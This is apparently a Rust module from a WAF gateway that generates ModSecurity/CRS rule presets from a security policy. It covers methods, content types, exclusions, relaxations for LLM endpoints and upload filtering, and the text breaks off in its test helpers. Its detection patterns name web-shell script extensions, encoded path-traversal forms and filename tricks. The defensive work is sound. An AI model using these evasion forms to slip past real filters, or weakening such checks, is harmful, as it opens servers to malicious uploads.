//! The security policy's WAF settings as SecLang: one engine preset per
//! distinct effective WAF profile (#175) — paranoia level, anomaly
//! threshold, the CRS's classes and mode, the semantic rules' mode,
//! disabled rules, exclusions, allowed methods and content types, and what
//! follows from the scope's handler (the LLM API's relaxation, gRPC's
//! content types).
//!
//! The generated rules are inserted before the last `[waf] rules` entry (the
//! CRS rule files), so they run after crs-setup and WaFi's own tuning and
//! before CRS initialisation reads the values, where crs-setup's own
//! settings are.
//!
//! A preset's rules are tagged with it (`wafi_modsec`'s `PRESET_TAG`), and a
//! request runs the preset of its scope, the site and route the router
//! resolved (`Waf::transaction`); scopes whose settings are the same share
//! one. The engine prepares the rules that only set `TX` once for each
//! preset, so a scope's settings do not make every request run CRS's
//! initialization again. Which scope takes which preset is written into
//! the text as comments ([`PRESET_MAP`]), so the rules and the map are
//! loaded and compared as one.
//!
//! `waf.semantic.block_at = "high"` takes Medium findings out of the
//! semantic verdicts, which other rules record instead.
//!
//! A capability in `detect` keeps its rules and loses its blocking ones:
//! the CRS's blocking evaluation (949110/949111, 959100/959101) or the
//! semantic verdicts (210004/210005), with `tx.wafi_crs_detect` or
//! `tx.wafi_semantic_detect` set for the rules that record what they would
//! have blocked (crates/wafi-core/waf/modes-*.conf).
//!
//! `waf.uploads` (the file types accepted) and `waf.raw_body` are rules of
//! the preset too: the first marks a refused upload, which one shared pair
//! of rules after the presets refuses (210120) or records (210110); the
//! second turns body access off for a body whose declared type the WAF
//! does not parse.

use std::fmt::Write;

use anyhow::{Context, bail, ensure};

use super::profiles::{ActionKind, BlockAt, CrsClass, Uploads, WafScope};
use crate::mode::Mode;
use crate::scope::ScopeKey;

/// What the LLM API's scopes take, in place of CRS's defaults: GET and
/// POST, JSON. Pipe-delimited as CRS 4.31+ requires (earlier releases match
/// by substring and accept it too).
const LLM_METHODS: &str = "|GET| |POST|";
const LLM_CONTENT_TYPES: &str = "|application/json|";
/// The LLM API's completion, embedding and Responses endpoints (OpenAI and
/// Azure OpenAI URL styles), whose arguments are model input: prompts, texts
/// to embed or their token ids, free text by design. The injection rules
/// (`LLM_INPUT_TAGS`) and the semantic rules would read every prompt
/// mentioning code, SQL or a path as an attack, so they leave those
/// arguments (and, for the semantic rules, the body) out there (the request
/// line, headers and cookies are still inspected; the LLM guard inspects
/// the prompts). On a route that takes its prefix off, the paths are below
/// the prefix.
const LLM_INPUT_PATHS: &str = "^/(?:openai/)?v1/(?:(?:chat/)?completions|embeddings|responses)$|^/openai/deployments/[^/]+/(?:(?:chat/)?completions|embeddings)$";
const LLM_INPUT_TAGS: &[&str] = &[
    "attack-sqli",
    "attack-xss",
    "attack-rce",
    "attack-injection-php",
    "attack-injection-generic",
    "attack-lfi",
    "attack-rfi",
    "attack-java",
    "attack-generic",
    "attack-protocol",
    "attack-fixation",
];
/// The semantic rules' tag, and what they read of a prompt.
const LLM_SEMANTIC: &[&str] = &[
    "ctl:ruleRemoveTargetByTag=wafi-semantic;ARGS",
    "ctl:ruleRemoveTargetByTag=wafi-semantic;REQUEST_BODY",
    "ctl:ruleRemoveTargetByTag=wafi-semantic;WAFI_PARSED_BODY",
    "ctl:ruleRemoveTargetByTag=wafi-semantic;WAFI_UNPARSED_BODY",
];
/// The defaults of reverse-proxy and file scopes: the CRS's, widened with
/// what browsers and APIs send as a matter of course, which the CRS's lists
/// refused as policy violations (docs/benchmarks/evaluation.md, "Combining the CRS and
/// the semantic rules"): the methods of REST APIs (TRACE stays refused);
/// `text/plain` (`navigator.sendBeacon`), CSP and Reporting API reports,
/// `text/ping` (the HTML standard's hyperlink auditing, `<a ping>`, which
/// browsers send with the body `PING`); `utf8`, a common spelling of
/// UTF-8. A body of a type no processor takes is still inspected
/// (`SecRequestBodyUnknownArgs`, CRS 901340).
/// Pipe-delimited as CRS 4.31+ requires (earlier releases match by
/// substring and accept it too).
const WEB_METHODS: &str = "|GET| |HEAD| |POST| |OPTIONS| |PUT| |PATCH| |DELETE|";
const WEB_CONTENT_TYPES: &str = "|application/x-www-form-urlencoded| |multipart/form-data| |text/xml| |application/xml| |application/soap+xml| |application/json| |text/plain| |text/ping| |application/csp-report| |application/reports+json|";
const WEB_CHARSETS: &str = "|utf-8| |utf8| |iso-8859-1| |iso-8859-15| |windows-1252|";
/// The CRS's restricted headers (`restricted_headers_basic`, CRS rule
/// 901165) less `Content-Encoding`, which the CRS restricts because WAF
/// engines cannot read a compressed request body: the gateway decodes one
/// (gzip, deflate, br, zstd; any other coding is refused) and the WAF
/// inspects it decoded (crates/wafi-core/src/coding.rs), so proxy scopes
/// take compressed bodies (telemetry, SDKs, OTLP exporters send them).
const WEB_RESTRICTED_HEADERS: &str = "/proxy/ /lock-token/ /content-range/ /if/ /x-http-method-override/ /x-http-method/ /x-method-override/ /x-middleware-subrequest/ /expect/";
/// Content types of gRPC requests (sites with `grpc`).
const GRPC_CONTENT_TYPES: &[&str] = &[
    "application/grpc",
    "application/grpc+proto",
    "application/grpc+json",
];

/// The semantic engine's rules (semantic.conf, crs-semantic.conf), the
/// verdicts among them, and the CRS's threshold set out of reach when the
/// two decide together (210010): with the semantic rules not blocking, the
/// CRS decides alone, at its own threshold.
const SEMANTIC_RULES: &str = "210001-210099";
const SEMANTIC_VERDICTS: &str = "210004-210005";
/// `block_at = "high"`: the verdict rules leave Medium findings out (they are
/// recorded by 210103/210104; budget hits still refuse, 210015/210016).
const BLOCK_HIGH: &[&str] = &[
    "ctl:ruleRemoveTargetById=210004;TX:semantic_medium",
    "ctl:ruleRemoveTargetById=210005;TX:semantic_medium",
    "setvar:tx.wafi_semantic_block_high=1",
];
const SEMANTIC_CRS_THRESHOLD: &str = "210010";
/// The CRS's rules past its initialization, and its blocking evaluations.
const CRS_RULES: &str = "911000-999999";
const CRS_BLOCKING: &[&str] = &["949110-949111", "959100-959101"];

/// Body types a `raw_body` scope still reads as the WAF reads them: those
/// whose values the engine's body processors, the GraphQL and gRPC guards
/// or an application's framework take apart. Matched anywhere in the
/// Content-Type, so a second type after a comma or a parameter keeps the
/// body read.
const STRUCTURED_TYPES: &str = r"(?i)(?:json|xml|urlencoded|multipart|form-data|graphql|grpc|yaml)";

/// Where an upload's file name is: multipart file names, and the headers
/// CRS reads them from.
const UPLOAD_NAMES: &str =
    "FILES|REQUEST_HEADERS:X-Filename|REQUEST_HEADERS:X_Filename|REQUEST_HEADERS:X-File-Name";

/// Extensions a web server runs wherever they are in a name (Apache's
/// multiple extensions, IIS): refused before the accepted last extension
/// too, unless accepted themselves.
const SERVER_SCRIPTS: &[&str] = &[
    "php[0-9]?",
    "phtml",
    "pht",
    "phar",
    "phps",
    "asp",
    "aspx",
    "ashx",
    "asmx",
    "cer",
    "asa",
    "jsp",
    "jspx",
    "shtml",
    "cgi",
    "pl",
    "py",
    "rb",
];

/// The variable a preset's rules set for an upload that is refused: where
/// the name is, and the name.
const UPLOAD_REFUSED: &str = "tx.wafi_upload_refused";

const FIRST_ID: u32 = 9_000_100;

/// The comment lines that give a preset its scopes: `# wafi-preset <name>
/// scope <site> [<route>]`, or `# wafi-preset <name> default` for requests
/// no site takes; the name [`NO_PRESET`] for none. A route no line names
/// runs its site's preset.
pub const PRESET_MAP: &str = "# wafi-preset ";

/// The preset name of the scopes that run none.
pub const NO_PRESET: &str = "-";

fn rule_ref(spec: &str) -> anyhow::Result<String> {
    let valid = |s: &str| !s.is_empty() && s.len() <= 9 && s.bytes().all(|b| b.is_ascii_digit());
    match spec.split_once('-') {
        Some((a, b)) if valid(a) && valid(b) => {
            ensure!(
                a.parse::<u64>()? <= b.parse::<u64>()?,
                "rule range {spec} is reversed"
            );
            Ok(spec.to_string())
        }
        None if valid(spec) => Ok(spec.to_string()),
        _ => bail!("{spec:?} is not a rule ID or ID range"),
    }
}

fn single_id(spec: &str) -> anyhow::Result<&str> {
    ensure!(
        !spec.is_empty() && spec.len() <= 9 && spec.bytes().all(|b| b.is_ascii_digit()),
        "exclusion rule {spec:?} must be a single rule ID (use tags or disable_rules for ranges)"
    );
    Ok(spec)
}

fn tag(spec: &str) -> anyhow::Result<&str> {
    ensure!(
        !spec.is_empty()
            && spec
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || "-_/.".contains(c)),
        "{spec:?} is not a valid rule tag"
    );
    Ok(spec)
}

/// `ctl` actions removing an exclusion's target from its rules and tags.
fn exclusion_ctls(rules: &[String], tags: &[String], target: &str) -> anyhow::Result<Vec<String>> {
    ensure!(
        !rules.is_empty() || !tags.is_empty(),
        "an exclusion needs rules or tags"
    );
    let target = self::target(target)?;
    let mut out = Vec::new();
    for rule in rules {
        out.push(format!(
            "ctl:ruleRemoveTargetById={};{target}",
            single_id(rule)?
        ));
    }
    for t in tags {
        out.push(format!("ctl:ruleRemoveTargetByTag={};{target}", tag(t)?));
    }
    Ok(out)
}

/// `ctl`s replacing rules' actions (`waf.rule_actions`): never `log` or
/// `challenge` for the floor's rules, never `challenge` or `block` for the
/// rules of a capability in `detect`.
fn rule_action_ctls(p: &super::profiles::WafProfile) -> anyhow::Result<Vec<String>> {
    let mut out = Vec::new();
    for (rules, tags, action) in &p.rule_actions {
        let action = action.as_str();
        for spec in rules {
            out.push(format!(
                "ctl:wafiRuleActionById={action};{}",
                rule_ref(spec)?
            ));
        }
        for t in tags {
            out.push(format!("ctl:wafiRuleActionByTag={action};{}", tag(t)?));
        }
    }
    if out.is_empty() {
        return Ok(out);
    }
    for (lo, hi) in &p.keep_actions {
        out.push(format!("ctl:wafiRuleActionKeep={lo}-{hi}"));
    }
    if p.rule_actions.iter().any(|(_, _, a)| *a != ActionKind::Log) {
        if p.crs == Mode::Detect {
            out.push(format!("ctl:wafiRuleActionRecordOnly={CRS_RULES}"));
        }
        if p.semantic == Mode::Detect {
            out.push(format!("ctl:wafiRuleActionRecordOnly={SEMANTIC_RULES}"));
            // The API's field-kind rules inspect for the semantic rules.
            let kinds = crate::api::kinds::RULE_IDS;
            let (first, last) = (kinds.start, kinds.end - 1);
            out.push(format!("ctl:wafiRuleActionRecordOnly={first}-{last}"));
        }
    }
    Ok(out)
}

/// The request conditions of an exclusion, as rules' (variable, operator).
fn conditions(methods: &[String], ips: &[String]) -> anyhow::Result<Vec<(&'static str, String)>> {
    let mut out = Vec::new();
    if !methods.is_empty() {
        for m in methods {
            ensure!(
                !m.is_empty() && m.bytes().all(|b| b.is_ascii_uppercase() || b == b'-'),
                "exclusion method {m:?} must be an upper-case method name"
            );
        }
        out.push(("REQUEST_METHOD", format!("@rx ^(?:{})$", methods.join("|"))));
    }
    if !ips.is_empty() {
        for ip in ips {
            ensure!(
                ip.parse::<std::net::IpAddr>().is_ok()
                    || ip.parse::<wafi_common::cidr::IpNet>().is_ok(),
                "exclusion ips: {ip:?} is not an address or CIDR"
            );
        }
        out.push(("REMOTE_ADDR", format!("@ipMatch {}", ips.join(","))));
    }
    Ok(out)
}

/// Whether the engine reads `variable`'s key as that name and no other: a
/// key written `/.../` is a regular expression over names, and a quoted one
/// loses its quotes. What an operator writes may be either; a name a client
/// sent is offered for an exclusion only when it is neither.
pub(super) fn names_one_key(variable: &str) -> bool {
    variable.split_once(':').is_none_or(|(_, key)| {
        let expression = key.len() > 2 && key.starts_with('/') && key.ends_with('/');
        !expression && !key.starts_with('\'')
    })
}

pub(super) fn target(spec: &str) -> anyhow::Result<&str> {
    ensure!(
        !spec.is_empty()
            && spec
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || "_:.-[]/*'@".contains(c)),
        "{spec:?} is not a valid exclusion target"
    );
    Ok(spec)
}

fn token_list(values: &[String], what: &str) -> anyhow::Result<()> {
    for v in values {
        ensure!(
            !v.is_empty()
                && v.chars()
                    .all(|c| c.is_ascii_alphanumeric() || "/+.-_".contains(c)),
            "{what} entry {v:?} is invalid"
        );
    }
    Ok(())
}

/// What one scope's preset does, validated: its `setvar`s and `ctl`s, and
/// its path exclusions (their `ctl`s and the path pattern).
#[derive(Clone, Debug, Default, PartialEq, Eq, Hash)]
struct Body {
    actions: Vec<String>,
    paths: Vec<(String, String)>,
    /// Exclusions with conditions: their `ctl`s, and the conditions as
    /// (variable, operator).
    conditional: Vec<(String, Vec<(&'static str, String)>)>,
    raw_body: bool,
    uploads: Option<Uploads>,
}

impl Body {
    fn is_empty(&self) -> bool {
        self.actions.is_empty()
            && self.paths.is_empty()
            && self.conditional.is_empty()
            && !self.raw_body
            && self.uploads.is_none()
    }

    /// The preset of a scope's settings.
    fn of(scope: &WafScope) -> anyhow::Result<Self> {
        let p = &scope.profile;
        let mut actions = Vec::new();
        if let Some(level) = p.paranoia {
            actions.push(format!("setvar:tx.blocking_paranoia_level={level}"));
            actions.push(format!("setvar:tx.detection_paranoia_level={level}"));
        }
        if let Some(t) = p.anomaly_threshold {
            actions.push(format!("setvar:tx.inbound_anomaly_score_threshold={t}"));
        }
        match &p.allowed_methods {
            Some(methods) => {
                token_list(methods, "allowed_methods")?;
                let list: Vec<String> = methods
                    .iter()
                    .map(|m| format!("|{}|", m.to_ascii_uppercase()))
                    .collect();
                actions.push(format!("setvar:'tx.allowed_methods={}'", list.join(" ")));
            }
            None if scope.llm.is_some() => {
                actions.push(format!("setvar:'tx.allowed_methods={LLM_METHODS}'"));
            }
            None => actions.push(format!("setvar:'tx.allowed_methods={WEB_METHODS}'")),
        }
        let grpc = || GRPC_CONTENT_TYPES.iter().map(|t| t.to_string());
        let types: Option<Vec<String>> = match &p.allowed_content_types {
            Some(types) => {
                token_list(types, "allowed_content_types")?;
                let mut types: Vec<String> = types.iter().map(|t| t.to_ascii_lowercase()).collect();
                if scope.grpc {
                    types.extend(grpc().filter(|g| !types.contains(g)).collect::<Vec<_>>());
                }
                Some(types)
            }
            None if scope.llm.is_some() => Some(vec![LLM_CONTENT_TYPES.trim_matches('|').into()]),
            // The web content types, and gRPC's on a gRPC site.
            None => Some(
                WEB_CONTENT_TYPES
                    .split_whitespace()
                    .map(|t| t.trim_matches('|').to_string())
                    .chain(grpc().filter(|_| scope.grpc))
                    .collect(),
            ),
        };
        if let Some(types) = types {
            let list: Vec<String> = types.iter().map(|t| format!("|{t}|")).collect();
            actions.push(format!(
                "setvar:'tx.allowed_request_content_type={}'",
                list.join(" ")
            ));
        }
        if scope.llm.is_none() {
            actions.push(format!(
                "setvar:'tx.allowed_request_content_type_charset={WEB_CHARSETS}'"
            ));
            actions.push(format!(
                "setvar:'tx.restricted_headers_basic={WEB_RESTRICTED_HEADERS}'"
            ));
        }
        match p.crs {
            Mode::Off => actions.push(format!("ctl:ruleRemoveById={CRS_RULES}")),
            crs => {
                for class in CrsClass::ALL.into_iter().filter(|c| !p.runs(*c)) {
                    for (lo, hi) in class.ranges() {
                        actions.push(format!("ctl:ruleRemoveById={lo}-{hi}"));
                    }
                }
                if crs == Mode::Detect {
                    for range in CRS_BLOCKING {
                        actions.push(format!("ctl:ruleRemoveById={range}"));
                    }
                    actions.push("setvar:tx.wafi_crs_detect=1".into());
                }
            }
        }
        match p.semantic {
            Mode::Off => {
                actions.push(format!("ctl:ruleRemoveById={SEMANTIC_RULES}"));
                actions.push(format!("ctl:ruleRemoveByTag={}", crate::api::kinds::TAG));
            }
            Mode::Detect => {
                actions.push(format!("ctl:ruleRemoveById={SEMANTIC_VERDICTS}"));
                actions.push(format!("ctl:ruleRemoveById={SEMANTIC_CRS_THRESHOLD}"));
                actions.push("setvar:tx.wafi_semantic_detect=1".into());
            }
            Mode::Block if p.block_at == BlockAt::High => {
                actions.extend(BLOCK_HIGH.iter().map(|a| a.to_string()));
            }
            Mode::Block => {}
        }
        for spec in &p.disable_rules {
            actions.push(format!("ctl:ruleRemoveById={}", rule_ref(spec)?));
        }
        let mut conditional = Vec::new();
        for e in &p.exclusions {
            let ctls = exclusion_ctls(&e.rules, &e.tags, &e.target)?;
            let conditions = conditions(&e.methods, &e.ips)?;
            if conditions.is_empty() {
                actions.extend(ctls);
            } else {
                conditional.push((ctls.join(","), conditions));
            }
        }
        actions.extend(rule_action_ctls(p)?);
        let mut paths = Vec::new();
        if let Some(prefix) = &scope.llm {
            ensure!(
                prefix.is_empty()
                    || (prefix.starts_with('/')
                        && !prefix.contains(['"', '\\', '\'', ' ', ';', '\r', '\n', '\0'])),
                "route {prefix:?} cannot be written into the WAF's rules"
            );
            let pattern = if prefix.is_empty() {
                LLM_INPUT_PATHS.to_string()
            } else {
                LLM_INPUT_PATHS.replace("^/", &format!("^{}/", regex::escape(prefix)))
            };
            let ctls: Vec<String> = LLM_INPUT_TAGS
                .iter()
                .map(|tag| format!("ctl:ruleRemoveTargetByTag={tag};ARGS"))
                .chain(LLM_SEMANTIC.iter().map(|c| c.to_string()))
                .collect();
            paths.push((ctls.join(","), pattern));
        }
        if p.uploads.as_ref().is_some_and(|u| u.mode == Mode::Detect) {
            actions.push("setvar:tx.wafi_uploads_detect=1".into());
        }
        Ok(Self {
            actions,
            paths,
            conditional,
            raw_body: p.raw_body,
            uploads: p.uploads.clone(),
        })
    }
}

/// The rules that mark an upload the scope does not accept (`setvar`
/// [`UPLOAD_REFUSED`]), numbered by `next`.
fn render_uploads(out: &mut String, next: &mut impl FnMut() -> u32, uploads: &Uploads, tag: &str) {
    let accepted: Vec<String> = uploads
        .extensions
        .iter()
        .map(|e| regex::escape(e))
        .collect();
    // No accepted extension: only the empty name of a file input left empty.
    let accepted = accepted.join("|");
    let name = if accepted.is_empty() {
        String::new()
    } else {
        // Directories before the name (an old browser's path) aside; no
        // control characters; no `:` (NTFS streams) or `;` (IIS) in the
        // name; nothing, not even a dot or a space, after the extension.
        format!(r"(?:(?:[^\x00-\x1f\x7f]*[/\x5c])?[^\x00-\x1f\x7f/\x5c:;]*\.(?:{accepted}))?")
    };
    let quoted = if accepted.is_empty() {
        r"\x22\x22".to_string()
    } else {
        format!(
            r"(?:\x22(?:[^\x22\x5c\x00-\x1f\x7f:;/]*\.(?:{accepted}))?\x22|[^\x22\s;\x5c:/]*\.(?:{accepted}))"
        )
    };
    // A request's own `Content-Disposition` (a raw upload names its file
    // there): exactly this, or refused.
    let disposition = format!(r"(?i)^\s*(?:attachment|inline)\s*;\s*filename\s*=\s*{quoted}\s*\z");
    // A server script's extension before the last one, or an encoded dot,
    // slash, `:`, `;` or control character, which an application that
    // decodes the name reads differently.
    let scripts: Vec<&str> = SERVER_SCRIPTS
        .iter()
        .copied()
        .filter(|s| {
            !uploads
                .extensions
                .iter()
                .any(|e| e == s || (*s == "php[0-9]?" && e.starts_with("php")))
        })
        .collect();
    let scripts = if scripts.is_empty() {
        String::new()
    } else {
        format!(r"\.(?:{})[. \t]|", scripts.join("|"))
    };
    let hidden = format!(r"(?i)(?:{scripts}%(?:[01][0-9a-f]|2[ef]|3[ab]|5c))");
    let mark = format!("setvar:'{UPLOAD_REFUSED}=%{{MATCHED_VAR_NAME}}: %{{MATCHED_VAR}}'");
    let head = |id: u32| format!("\"id:{id},phase:2,pass,nolog,t:none{tag}");
    let _ = writeln!(
        out,
        "SecRule {UPLOAD_NAMES} \"!@rx (?i)^{name}\\z\" {},{mark}\"",
        head(next())
    );
    let _ = writeln!(
        out,
        "SecRule {UPLOAD_NAMES}|REQUEST_HEADERS:Content-Disposition \"@rx {hidden}\" {},{mark}\"",
        head(next())
    );
    let _ = writeln!(
        out,
        "SecRule REQUEST_HEADERS:Content-Disposition \"@rx (?i)filename\" {},chain\"",
        head(next())
    );
    let _ = writeln!(
        out,
        "  SecRule REQUEST_HEADERS:Content-Disposition \"!@rx {disposition}\" \"t:none,{mark}\""
    );
    // A part's `filename*` is read by some applications instead of the
    // `filename` judged above; browsers send none (RFC 7578 §4.2).
    let _ = writeln!(
        out,
        "SecRule MULTIPART_PART_HEADERS \"@rx (?i)\\bfilename\\s*\\*\" {},{mark}\"",
        head(next())
    );
    // Multipart other than form-data: its files are not read.
    let _ = writeln!(
        out,
        "SecRule REQUEST_HEADERS:Content-Type \"@rx (?i)multipart/\" {},chain\"",
        head(next())
    );
    let _ = writeln!(
        out,
        "  SecRule REQUEST_HEADERS:Content-Type \"!@rx (?i)^multipart/form-data[ \\t]*(?:;|\\z)\" \"t:none,{mark}\""
    );
}

/// The verdict on what [`render_uploads`] marked, after every preset:
/// refused (210120), or recorded where the scope is in `detect` (210110).
fn render_upload_verdicts(out: &mut String) {
    let message = "Upload of a file type this scope does not accept";
    for (id, what, detect, actions) in [
        (210120, "", "@eq 0", "deny,status:403"),
        (210110, " (detect)", "@gt 0", "pass"),
    ] {
        let detect_tag = if what.is_empty() {
            ""
        } else {
            ",tag:'wafi-detect'"
        };
        let _ = writeln!(
            out,
            "SecRule &{} \"@gt 0\" \"id:{id},phase:2,{actions},log,t:none,severity:'CRITICAL',\
             msg:'{message}{what}',logdata:'%{{TX.wafi_upload_refused}}',tag:'wafi-upload'{detect_tag},chain\"",
            UPLOAD_REFUSED.replace("tx.", "TX:")
        );
        let _ = writeln!(
            out,
            "  SecRule &TX:wafi_uploads_detect \"{detect}\" \"t:none\""
        );
    }
}

/// Write `body` as rules numbered from `id`, with `tag` (`,tag:'…'` or
/// nothing) in each rule's actions.
fn render_body(out: &mut String, id: &mut u32, body: &Body, tag: &str) {
    let mut next = || {
        *id += 1;
        *id - 1
    };
    if !body.actions.is_empty() {
        let _ = writeln!(
            out,
            "SecAction \"id:{},phase:1,pass,nolog,t:none{tag},{}\"",
            next(),
            body.actions.join(",")
        );
    }
    if body.raw_body {
        // Without a declared type, or with one that is not structured. Two
        // Content-Types are read as before.
        let _ = writeln!(
            out,
            "SecRule &REQUEST_HEADERS:Content-Type \"@eq 0\" \"id:{},phase:1,pass,nolog,t:none{tag},ctl:requestBodyAccess=Off\"",
            next()
        );
        let _ = writeln!(
            out,
            "SecRule &REQUEST_HEADERS:Content-Type \"@eq 1\" \"id:{},phase:1,pass,nolog,t:none{tag},chain\"",
            next()
        );
        let _ = writeln!(
            out,
            "  SecRule REQUEST_HEADERS:Content-Type \"!@rx {STRUCTURED_TYPES}\" \"t:none,ctl:requestBodyAccess=Off\""
        );
    }
    if let Some(uploads) = &body.uploads {
        render_uploads(out, &mut next, uploads, tag);
    }
    for (ctls, conditions) in &body.conditional {
        let last = conditions.len() - 1;
        for (i, (variable, operator)) in conditions.iter().enumerate() {
            let chain = if i < last { ",chain" } else { "" };
            let _ = if i == 0 {
                writeln!(
                    out,
                    "SecRule {variable} \"{operator}\" \"id:{},phase:1,pass,nolog,t:none{tag}{chain},{ctls}\"",
                    next()
                )
            } else {
                writeln!(out, "  SecRule {variable} \"{operator}\" \"t:none{chain}\"")
            };
        }
    }
    for (ctls, pat) in &body.paths {
        // `REQUEST_FILENAME` is already single-decoded by `wafi-modsec`'s
        // `RequestData::set_uri`; do NOT run `t:urlDecodeUni` a second time,
        // which would turn double-encoded `%252e%252e` or IIS `%u002e%u002e`
        // into `..` and match the exclusion while upstream routes elsewhere.
        let _ = writeln!(
            out,
            "SecRule REQUEST_FILENAME \"!@contains ;\" \"id:{},phase:1,pass,nolog,t:none{tag},chain,{ctls}\"",
            next()
        );
        let _ = writeln!(
            out,
            "  SecRule REQUEST_FILENAME \"@rx {pat}\" \"t:none,t:normalizePathWin\""
        );
    }
}

/// Engine settings for response inspection, when any site or route asks
/// for it. Only those scopes' responses are ever given to the engine.
pub fn response_directives(policy: &super::policy::Policy) -> String {
    let inspecting: Vec<_> = policy
        .sites
        .values()
        .chain(policy.routes.values())
        .filter(|s| s.inspect_responses)
        .collect();
    if inspecting.is_empty() {
        return String::new();
    }
    let limit = inspecting
        .iter()
        .map(|s| s.response_limit_bytes)
        .max()
        .unwrap_or(0);
    let mut types: Vec<String> = inspecting
        .iter()
        .flat_map(|s| s.response_types.iter().map(|t| t.to_ascii_lowercase()))
        .filter(|t| {
            t.chars()
                .all(|c| c.is_ascii_alphanumeric() || "/+.-".contains(c))
        })
        .collect();
    types.sort();
    types.dedup();
    format!(
        "SecResponseBodyAccess On\nSecResponseBodyMimeType {}\nSecResponseBodyLimit {limit}\nSecResponseBodyLimitAction ProcessPartial\n",
        types.join(" ")
    )
}

/// Everything the gateway adds to the WAF's rules from its policy: the
/// presets ([`generate`]), response inspection ([`response_directives`])
/// and the virtual patches' SecLang.
pub fn render(policy: &super::policy::Policy, patches: &str) -> anyhow::Result<String> {
    let mut out = generate(&policy.waf)?;
    out.push_str(&policy.api_kind_rules);
    out.push_str(&response_directives(policy));
    out.push_str(patches);
    Ok(out)
}

/// The presets of the scopes' WAF settings (`None`: requests no site
/// takes): CRS's early blocking for every request, then each distinct
/// preset, its rules tagged with it, then which scope runs which.
pub fn generate(scopes: &[(Option<ScopeKey>, WafScope)]) -> anyhow::Result<String> {
    let mut out = String::from("# Generated by wafi-gateway from the security policy.\n");
    let mut id = FIRST_ID;
    // Requests are judged on their request line and headers before the
    // body is read (and, for the LLM API, before authentication).
    render_body(
        &mut out,
        &mut id,
        &Body {
            actions: vec!["setvar:tx.early_blocking=1".into()],
            ..Body::default()
        },
        "",
    );
    let mut presets: Vec<Body> = Vec::new();
    let mut map = String::new();
    for (scope, settings) in scopes {
        let body = if settings.profile.mode == Mode::Off {
            Body::default()
        } else {
            Body::of(settings).with_context(|| match scope {
                Some(s) => format!("waf of {s}"),
                None => "waf of [defaults]".into(),
            })?
        };
        let name = if body.is_empty() {
            NO_PRESET.to_string()
        } else {
            let index = match presets.iter().position(|b| *b == body) {
                Some(index) => index,
                None => {
                    presets.push(body);
                    presets.len() - 1
                }
            };
            (index + 1).to_string()
        };
        let _ = match scope {
            Some(ScopeKey {
                site,
                route: Some(route),
                ..
            }) => writeln!(map, "{PRESET_MAP}{name} scope {site} {route}"),
            Some(ScopeKey {
                site, route: None, ..
            }) => {
                writeln!(map, "{PRESET_MAP}{name} scope {site}")
            }
            None => writeln!(map, "{PRESET_MAP}{name} default"),
        };
    }
    for (index, body) in presets.iter().enumerate() {
        let tag = format!(
            ",tag:'{}{}'",
            wafi_modsec::engine::ruleset::PRESET_TAG,
            index + 1
        );
        render_body(&mut out, &mut id, body, &tag);
    }
    if presets.iter().any(|p| p.uploads.is_some()) {
        render_upload_verdicts(&mut out);
    }
    out.push_str(&map);
    Ok(out)
}

/// The SecLang of one scope's settings applying to every request, as the
/// presets were before them: what a scope's preset must do
/// (`presets_do_what_their_settings_do_alone`).
#[cfg(test)]
fn generate_alone(settings: &WafScope) -> anyhow::Result<String> {
    let mut out = String::from("# Generated by wafi-gateway from the security policy.\n");
    let mut id = FIRST_ID;
    render_body(
        &mut out,
        &mut id,
        &Body {
            actions: vec!["setvar:tx.early_blocking=1".into()],
            ..Body::default()
        },
        "",
    );
    if settings.profile.mode != Mode::Off {
        let body = Body::of(settings)?;
        render_body(&mut out, &mut id, &body, "");
        if body.uploads.is_some() {
            render_upload_verdicts(&mut out);
        }
    }
    Ok(out)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::config::Config;
    use crate::security::feeds::Feeds;
    use crate::security::policy::Policy;
    use crate::waf::{RequestHead, Verdict, Waf};
    use std::path::PathBuf;
    use wafi_http_types::HeaderMap;

    fn root() -> PathBuf {
        PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../..")
    }

    /// An LLM site, proxy sites (one with a route the LLM API serves,
    /// taking its prefix off, and a route of its own), a gRPC site and a
    /// catch-all.
    fn config(semantic: bool) -> Config {
        Config::parse(&format!(
            r#"
            admin_token_file = "/unused"
            [waf]
            crs = "{}/third_party/coreruleset"
            semantic = {semantic}

            [[sites]]
            name = "llm"
            hosts = ["llm.example.com"]
            kind = "llm"

            [[sites]]
            name = "app"
            hosts = ["app.example.com", "www.example.com"]
            kind = "proxy"
            upstreams = ["http://127.0.0.1:1"]
              [[sites.routes]]
              path = "/editor/"
              upstreams = ["http://127.0.0.1:1"]
              [[sites.routes]]
              path = "/ai/"
              kind = "llm"
              strip_prefix = true

            [[sites]]
            name = "strict"
            hosts = ["strict.example.com"]
            kind = "proxy"
            upstreams = ["http://127.0.0.1:1"]

            [[sites]]
            name = "twin"
            hosts = ["twin.example.com"]
            kind = "proxy"
            upstreams = ["http://127.0.0.1:1"]

            [[sites]]
            name = "rpc"
            hosts = ["rpc.example.com"]
            kind = "proxy"
            upstreams = ["http://127.0.0.1:1"]
            grpc = true

            [[sites]]
            name = "files"
            hosts = ["files.example.com"]
            kind = "static"
            root = "/srv"

            [[sites]]
            name = "any"
            kind = "proxy"
            upstreams = ["http://127.0.0.1:1"]
            "#,
            root().display()
        ))
        .unwrap()
    }

    fn compile(config: &Config, policy: &str) -> anyhow::Result<Policy> {
        Policy::compile(Policy::parse(policy)?, &Feeds::new(None), config)
    }

    fn waf_for(config: &Config, policy: &str) -> (Waf, String) {
        let policy = compile(config, policy).unwrap();
        let text = generate(&policy.waf).unwrap();
        let waf = Waf::load(config.waf.as_ref().unwrap(), 1 << 20, &text).unwrap();
        (waf, text)
    }

    fn scope(site: &str, route: Option<&str>) -> ScopeKey {
        match route {
            Some(route) => ScopeKey::route(site, route),
            None => ScopeKey::site(site),
        }
    }

    fn verdict(
        waf: &Waf,
        scope: Option<&ScopeKey>,
        method: &str,
        uri: &str,
        content_type: Option<&str>,
        body: &[u8],
    ) -> Option<Verdict> {
        let mut headers = HeaderMap::new();
        headers.insert("host", "example.com".parse().unwrap());
        headers.insert("accept", "*/*".parse().unwrap());
        headers.insert("user-agent", "Mozilla/5.0".parse().unwrap());
        if let Some(ct) = content_type {
            headers.insert("content-type", ct.parse().unwrap());
            headers.insert("content-length", body.len().into());
        }
        let head = RequestHead {
            method,
            uri,
            version: "HTTP/1.1",
            headers: &headers,
            authority: None,
            peer: "203.0.113.7:5000".parse().unwrap(),
            scope,
        };
        let whole = waf.check_body(&head, body);
        // Phase 1 kept and the body phase gone on with it: the same.
